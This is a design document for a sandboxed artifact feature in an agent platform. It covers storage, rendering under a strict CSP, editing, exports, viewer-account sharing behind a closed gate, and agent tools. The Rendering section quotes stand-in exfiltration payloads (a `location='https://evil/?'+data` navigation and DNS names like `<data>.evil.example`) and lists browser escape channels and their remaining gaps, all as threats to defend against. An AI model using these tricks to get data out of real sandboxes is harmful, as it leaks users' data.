# Artifacts (v0.1.50, separate from v0.1.49)

Owner/manager request 2026-12-22: Claude-like artifacts. The agent explains with a web page, not only text; code artifacts render html, js, css, md, uml and similar;
web artifacts have a public URL only authenticated people can open; a library (grid/list, search, type filter, pin, "new" tiles);
documents, slides, spreadsheets, design, data, whiteboard; a reader clicks a part of an artifact and asks about it.

## What exists (do not confuse or break)
- `artifacts` table, `apps/control/src/artifacts.ts`, `/api/artifacts/:id`: files of sandbox runs. NOT this feature. New names: `studio_artifacts`, `/api/studio/*`, files `studio-*`.
- `library.tsx`, `/api/library`: the agents/skills library. Not this feature.
- `native-share.ts`: token links to a conversation without a login. Not enough here: these links need authentication.
- Auth: better-auth, one principal kind for people (`owner`), sign-up disabled. Remote access: Tailscale Serve or Cloudflare Access (`remote-access.ts`).
- Before step 2 no mermaid, chart, spreadsheet or office library was installed (now: see "Web windows"). Web Markdown: `parseMarkdown` in `agent-chat-model.ts`.

## Data
`studio_artifacts`: id uuid, title, kind, session_id/run_id (nullable), pinned, archived_at, created_at, updated_at, opened_at, current_version.
`studio_artifact_versions`: artifact_id, version, files (JSON: path -> text; entry path), sha256, size, author (`agent`|`owner`), note, created_at. Versions are immutable; an edit adds one. Expand-only migration.
Kinds: `web`, `code`, `document`, `slides`, `spreadsheet`, `design`, `data`, `whiteboard`. Limits: 2 MB per version, 50 files, 200 versions.
`design` and `web` start at an .html file. Deleting a conversation or run keeps its artifacts (the reference becomes NULL). Titles, pin and archive are not versioned.
Structured kinds hold one JSON file with a zod schema in `packages/contracts/src/studio.ts`: document (Markdown blocks), slides (slides with layout, Markdown/shape/image/chart elements, notes),
spreadsheet (sheets, sparse cells with value/formula/format), data (table plus chart specs), whiteboard (shapes, arrows, notes, text). `design` and `web` are HTML/CSS/JS.

## Rendering is hostile-input safe
- Artifact code NEVER runs on the console's origin. It runs in `<iframe sandbox="allow-scripts">` WITHOUT `allow-same-origin` (opaque origin), served with its own CSP:
  `default-src 'none'; script-src 'unsafe-inline' blob:; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'`.
  No cookies, no network, no top navigation, no popups, no downloads. Opened directly, the same response header carries `sandbox allow-scripts`.
- Markdown, UML and structured kinds are rendered by our own code to elements, never through raw HTML.
- Libraries are bundled and pinned (no CDN). UML: Mermaid syntax first, PlantUML only for the subset rendered locally; never sent to a public server.
- The console sets the iframe's `src` to `/api/studio/artifacts/:id/frame?version=N`. Its own navigation carries the owner's cookie; the document gets an opaque origin and sees none. No capability URL.
- Two nested sandboxed documents (`studio-frame.ts`): a fixed shell (holds the nonce, talks to the console) and the artifact in its `srcdoc`. Needed because a sandboxed page may navigate itself
  (`location='https://evil/?'+data`) and no CSP of its own stops that; the shell's `frame-src 'none'` does.
- The CSP adds `frame-src 'none'; frame-ancestors 'self'; require-trusted-types-for 'script'; trusted-types default; sandbox allow-scripts`. WebRTC is covered by no CSP directive browsers know, so the first script
  removes the RTC constructors and the history methods (WebKit and Firefox let a sandboxed frame move the tab) and refuses `srcdoc`/`javascript:` windows (Trusted Types). Frames inside an artifact therefore do not work. Without Trusted Types in the browser, WebRTC from a nested frame stays possible.
- Names and connections. No CSP directive covers connection hints, and engines connect ahead of requests they then refuse; a name that is looked up can carry data (`<data>.evil.example`). On 2026-12-28 a detector for DNS names and TCP connections showed what the
  request-level tests had missed, each time without a single request: `<link rel=preconnect|dns-prefetch>` (WebKit, Firefox), a script's click on a link with `target=_blank` (WebKit), a page that navigates itself by `location=` or a refresh (Chromium), the reader's button going down on a link (Firefox). Now:
  - An artifact gets no link element: `<link` in its files and in any HTML it parses becomes `<basefont` (void like `<link>`, does nothing), and the first script closes the ways to make one (`createElement`, `createElementNS`, `createDocument`, customized elements, `setHTML`). Its own stylesheets are inlined as before.
  - Every click on a link is cancelled after the page's own listeners have seen it (or where they stop it); a script's click that could not be cancelled there is not sent. `#part` links scroll. Shadow roots are always open ones, so that links inside are seen.
  - The document switches DNS prefetch off for itself, and `Connection-Allowlist: ()` stops the rest in Chromium.
  - Known limits: a Chromium without that header still looks up the address a page navigates itself to (seen working in 156 and 157); script text with an unspaced comparison like `a<link ` is changed too; HTML a script parses makes no declarative shadow roots.
- Files of a version are put into one document by the server (relative stylesheets, scripts, SVG images); JavaScript modules importing each other by path do not work.
- Parent and frame talk only by postMessage with a fixed schema, checked by `event.source` and a per-load nonce.

## Asking about a part
The frame reports the clicked element (short text, tag, stable selector, max 2 KB). The console shows a question box beside it. The question goes to a side conversation of the artifact with the selection quoted as untrusted data. "Apply" creates a new version.
A viewer of a shared link never reaches the owner's agent or tools and cannot ask at all for now (see Sharing, "Not built").

## Web windows (steps 2 and 3)
- `/studio` (window 아티팩트, `studio-library.tsx`) lists titles, kinds and dates only; `/studio/:id` (`studio-viewer.tsx`) shows one artifact. Desktop app id `studio`, owner-only.
- `web`, `design` and HTML code run in `StudioFrame` (`studio-pick.tsx`), the one place an artifact's code runs. A `code` artifact that starts at a .js or .css file is answered by the same frame route
  as a small page of ours around it (`studioPreviewPage`: console output, a sample of elements), with the same CSP and sandbox (`studioHasFrame`; `frameable` keeps meaning an HTML entry).
- Everything else is drawn by `studio-render.tsx` as React elements. Source is highlighted by highlight.js, whose markup is read into text pieces (`studio-highlight.ts`).
- Mermaid (`studio-diagram.ts`) never runs on the console's origin: a hidden `sandbox="allow-scripts"` frame without network draws the diagram and reports shapes as data; the console accepts only listed
  elements, attributes and value shapes and makes the SVG itself. Links, images and HTML in a diagram are dropped. The library is `@mermaid-js/tiny` (one file; no mindmap, architecture, KaTeX), fetched from the console when the first diagram is shown.
- PlantUML: the common part of sequence, class and state diagrams is rewritten as Mermaid (`studio-plantuml.ts`); any other line is named in a message, with the source.
- Formulas: `studio-sheet.ts`, a bounded evaluator; an unsupported one shows the value stored beside it, else its text.
- A question goes through `POST /api/native-agent/sessions` and `…/messages` only when the owner presses 보내기 (`studio-ask.tsx`, text in `studioQuestion`). Every line of the selection is quoted as untrusted. While the question box
  is open, a later message of the frame cannot change the selection. The side conversation's id is kept in this browser profile (`localStorage`): another browser starts its own.
- An artifact can fake what was picked (never the sending): the owner sees the quoted text before sending.

## Editing, exports and imports (step 4)
- `studio-editor.tsx` (loaded on demand) holds what all editors share: 200 undo steps, one new version per save with `baseVersion`, and a question before unsaved changes are left. Unsaved content is also a draft of the browser tab
  (`sessionStorage`; in memory only when it is too large). On 409 nothing is written: the owner saves on top of the newer version, saves as a new artifact, or goes on editing. Only the current version can be edited.
- One file per kind (`studio-edit-*.tsx`) over pure functions (`studio-document.ts`, `studio-sheet-edit.ts`, `studio-slides-edit.ts`, `studio-data-edit.ts`, `studio-board.ts`). `EditGrid` (`studio-grid.tsx`) is the table of sheets, data and slide charts.
- Schema: the only addition is the whiteboard element `draw` (freehand: x,y pairs). Stored versions stay valid; code older than step 4 refuses a board that has one.
- Documents read `*기울임*` as italic (`parseMarkdown` option `emphasis`); the chat does not.
- Exports (`studio-export*.ts`, `studio-zip.ts`, `studio-xml.ts`) are our own writers, without a new library, and run in the browser. All text is escaped; no macro, script or external relationship is written. DOCX and PPTX write a link as text with its address.
  XLSX keeps a formula only when all its functions are ours (`knownFormula`), else its stored value; a text that looks like a formula is stored as text with quotePrefix. CSV puts an apostrophe before a text starting with = + - @ (also full-width or after white space).
- PDF is the browser's print dialog (`studio-print.tsx`): it has the Korean fonts and keeps text selectable; a writer of our own would have to ship whole fonts.
- Imports (`studio-import.ts`): CSV/TSV/Markdown up to 4 MB, XLSX up to 10 MB. The archive may have 2,000 entries, 30 MB per entry, 60 MB in all and a ratio of 200; sizes are counted while inflating. Paths leaving the archive, overlapping,
  repeated or encrypted entries, ZIP64, DOCTYPE and entities are refused. The result must fit a version (50,000 cells, 2 MB); more is refused, never cut off. Macros, pictures, charts and external links of an XLSX are not read.
- DOCX import (headings, quotes, lists, tables, bold and italic: `studio-import-docx.ts`), PPTX text import and their fidelity limits: [Office 아티팩트](office-artifacts.md).
- Provenance: `artifact_read` and any message that carries an artifact's title or a quoted part (`quotesStudioContent`, judged by the server from the text itself) mark the run as having read untrusted content (`run-taint.ts`).

## Sharing (step 5)
Code: `studio-shares.ts` (store and rules), `studio-share-routes.ts` (owner), `studio-viewer-routes.ts` (viewers), `packages/contracts/src/studio-share.ts`; web: `studio-share.tsx` (the 공유 dialog), `viewer.html` + `viewer-app.tsx` (the viewers' page). Migration 0058.

**The gate is closed.** `studioFrameIsolation` (contracts/studio-share.ts) records per browser whether the hostile artifacts stay inside the frame. While Safari or Firefox is `false`, no share, invite or viewer account can be made, nothing is sent through a messenger and every viewer
route refuses, whatever the tables say; taking access away still works. It is a constant in the source, never a setting. Open it only after both engines passed every test of `studio-frame-browser.test.ts` and `studio-shared-browser.test.ts` AND a security review with the browsers as shipped (the retail Safari and Firefox, not Playwright's builds).
See [the shipped-browser release check](studio-shipped-browser-gate.md) for current evidence, open blockers and the owner runbook.

State on 2026-12-28: it was opened for a few hours on Playwright results alone and closed again after an independent review, unreleased. The expanded browser tests include name lookups and connections (see "Rendering"); these tests do not replace review with shipped browsers.
Earlier the tests found two holes, now closed: in both engines `history.back()` in the sandbox moved the whole tab (the frame's first script takes the history methods away), and in Firefox `top.close()` closed a tab with a single history entry (`keepTabOpen` in `studio-pick.tsx` adds one; whoever embeds the frame must do the same).
Run them with `STUDIO_ENGINES=webkit,firefox` (a missing engine is then an error), `STUDIO_REPEAT=25` for ways out that are open only sometimes. The names a browser looks up come from its own network log (Chromium, Firefox) or from a DNS server inside the test, which WebKit needs:
run the file in a Linux container with Playwright's browsers and `--dns 127.0.0.1`, as root (`studio-name-recorder.ts`), and set `STUDIO_REQUIRE_DNS=1` to fail instead of skipping if no recorder is available. Elsewhere that one test is skipped for WebKit and says so. The tests inject an open gate (`StudioSharesOptions.isolation`); Control never passes it.

What the viewer side relies on (the author's own notes, not the review the gate asks for): the outer page uses an own-origin CSP, denies framing and suppresses referrers, caching and indexing. Owner cookies and proxy identity cannot authorize the viewer API. Item, frame and watch require a separate viewer session and check the named share; watch removes the rendered content on loss of access. Mutations check origin and the viewer request marker; sign-out also checks a session-bound CSRF token. The artifact frame keeps an opaque origin and uses the same sandbox, CSP and Trusted Types checks as the console preview. The link is an identifier, not a bearer grant; revocation cannot erase a screenshot or copy already made by a recipient.

- Accounts (owner's decision, 2026-12-22): AgentOS viewer accounts, no sign-up. The owner makes an invite link, shown once, valid 72 hours, usable once; the invited person sets a password (12 to 128 characters). A new invite is also how a forgotten password is replaced.
  Tables `studio_viewers`, `studio_viewer_invites`, `studio_viewer_sessions`; only the owner's kind of password hash and SHA-256 of tokens are stored. The invite token is behind `#`, so it reaches no log.
- Apart from the owner: own tables (no reference to `auth_*`), own cookie `agentos_viewer` (`__Secure-` over HTTPS; HttpOnly, SameSite=Strict, `Path=/shared`), own lookup. A viewer session is no `Principal`. The owner's cookie is not read under `/shared`; a trusted-proxy identity signs nobody in there.
- Routes of a viewer: `/shared`, `/shared/*` (page), `/shared/api/session|sign-in|sign-out|invite`, `/shared/api/items/:id`, `…/frame`, `…/watch`. `installViewerGate` answers 403 on every other route to a request that carries a viewer's cookie or token, before the route runs.
  `studio-viewer-gate.test.ts` starts a whole Control and sends a real viewer session to every route Fastify registered.
- A share (`studio_shares`, one active per artifact) names its viewers, an optional expiry and a fixed version or always the newest. Off by default; the dialog proposes the current version and 7 days. Revoking is for good: sharing again makes another link. Only the owner can manage shares and viewer accounts. A separate owner-confirmed delivery flow can create one restricted share (below); the agent itself cannot list or change grants.
- Ending access is immediate: every request reads session, account and share again; open pages listen to `watch` and hide the artifact when it says `ended`, when the server is gone, or when it has been silent for 25 seconds. Changes made by another Control and expiry are noticed within 2 seconds.
- One answer (404, not before 60 ms) for unknown, revoked, expired and foreign links; without a session always 401. A viewer gets title, kind and content of the shown version only: no version number or note, no ids, dates or author. Web pages and designs go out through the frame alone (unreferenced files never),
  slides without speaker notes. Source code keeps its file names. `no-store`, `no-referrer`, `noindex`, no third-party request (the page's CSP: own files and two hashed scripts for the diagram frame, written into `viewer.html` by the build).
- A viewer's browser without Trusted Types does not get the frame (part of its protection depends on them).
- Limits: 10 failures per address (IPv6: /64) and 20 per account in 15 minutes, counted from the start of an attempt; at most two password hashes at a time; the request budget of `/shared` is separate from the owner's. Sessions end after 24 hours or 4 idle hours; 5 per viewer.
- Access log (`studio_share_log`): sign-ins, failures, openings, refused links with time, viewer and coarse address (/24, /48); a typed name that is no account is not kept. 90 days, at most 4,000 entries plus 1,000 failures.
- Not built: questions by viewers. The console's model path (`lightText` → `streamApproved`) also serves connections that delegate to a command-line agent on this computer (Antigravity CLI) under the owner's profile, and which connection answers is decided at run time;
  that a viewer's question never meets the owner's tools or profile cannot be guaranteed. It needs a path of its own with an allow-list of plain API connections.
- No tunnel or port is opened for sharing: without a public address (설정 → 원격 접속) the links work on this computer only, and the dialog says so.

## Agent tools
`artifact_create`, `artifact_update` (new version, optional exact-text edits), `artifact_read`, `artifact_list`. Content passes secret redaction. The agent cannot share, change readers or delete.
Owner and manager runs only (not automations). All four are optional tools behind one prompt line; a saved version emits the conversation event `artifact.saved` (`StudioSavedEvent`).


The `artifact.saved` card can expand an owner-only, read-only preview of the exact saved version using Studio's renderers and sandbox frame. It leaves the dedicated Artifacts app available for editing and sharing. The in-chat preview does not use the viewer routes or change the public sharing gate.

### Send through a messenger

Built and tested with an injected gate; refused (`sharing_locked`) before anything is read or asked while the gate is closed, and again after the answer and at the connector.

With the existing `message` tool enabled, use `action: "artifact_share"` with `artifactId`, one exact `target` already allowed by `agent.messageTargets` and the connector, and the existing `viewerLogin` named by the owner. `version` defaults to the version current when the card is prepared; `expiresInDays` defaults to 7 (1–30). A configured HTTPS public console address is required. Only a direct owner run in the artifact's own console conversation can request this, and, as for `sessions_send`, not a run that read outside content (also `artifact_read` or a quoted artifact) or a secret, or that was handed over: the owner asks again in a new message. This is checked before the card, after the answer and at the connector.

The card (`studio-delivery-card.ts`) shows the title, kind, fixed version (and the newest one), viewer login, the destination's name with its exact Discord/Slack/Telegram channel or thread, the exact UTC expiry (counted from the approval request), the artifact ID and a short preview of the content. Known secrets are masked; text of others stays on its own marked line. The viewer sees the title exactly as the card showed it, also when the artifact is renamed while the card waits or later. The approval is mandatory even if ordinary message confirmations are off; only the owner in person can answer it. Full-permission mode opens no card: it refuses the delivery.

After approval, Control rechecks the owner session, viewer, artifact and destination (also its name) and sends only the new `/shared/:id` viewer URL to that destination. No console URL, invite, fallback destination, or agent-visible link. The link is read-only and cannot be retargeted, extended or switched to a newer version. Revoke it with **공유 → 공유 끄기**. If the artifact already has an unrevoked link, Control leaves it alone and shows no card; the owner can explicitly revoke it before trying again. A failed or ambiguous send is not retried or rerouted; Control revokes only the link it just made, and asks the owner to revoke manually if cleanup itself cannot be confirmed. Making and revoking such a link is audited (`studio.shared`, `studio.share_revoked`, `messenger: true`).

An unauthenticated recipient sees the existing viewer sign-in screen and no artifact. Only the named, already set-up viewer account can open it; other viewer accounts get the same response as for an unknown share. If the intended recipient has no account, the owner must separately invite them and wait for them to finish setup. The messenger channel does not prove the recipient's viewer identity. **Owner decision if anonymous access is wanted:** it is not part of this flow and requires separate approval and design; no invite or login bypass is sent automatically.

## Steps
1. Contracts, storage, owner routes, agent tools, sandboxed frame route (server).
2. Renderers and viewer: code, Markdown, UML, web frame, versions, element pick and question box (web). Done.
3. Library window; chat card for an artifact. Done.
4. Editors, exports and imports: document, slides, spreadsheet, data, whiteboard. Done.
5. Sharing with sign-in, readers, access log and owner-approved messenger delivery. Built, but locked (`studioFrameIsolation`) until the security review with the shipped browsers; questions by viewers left out.
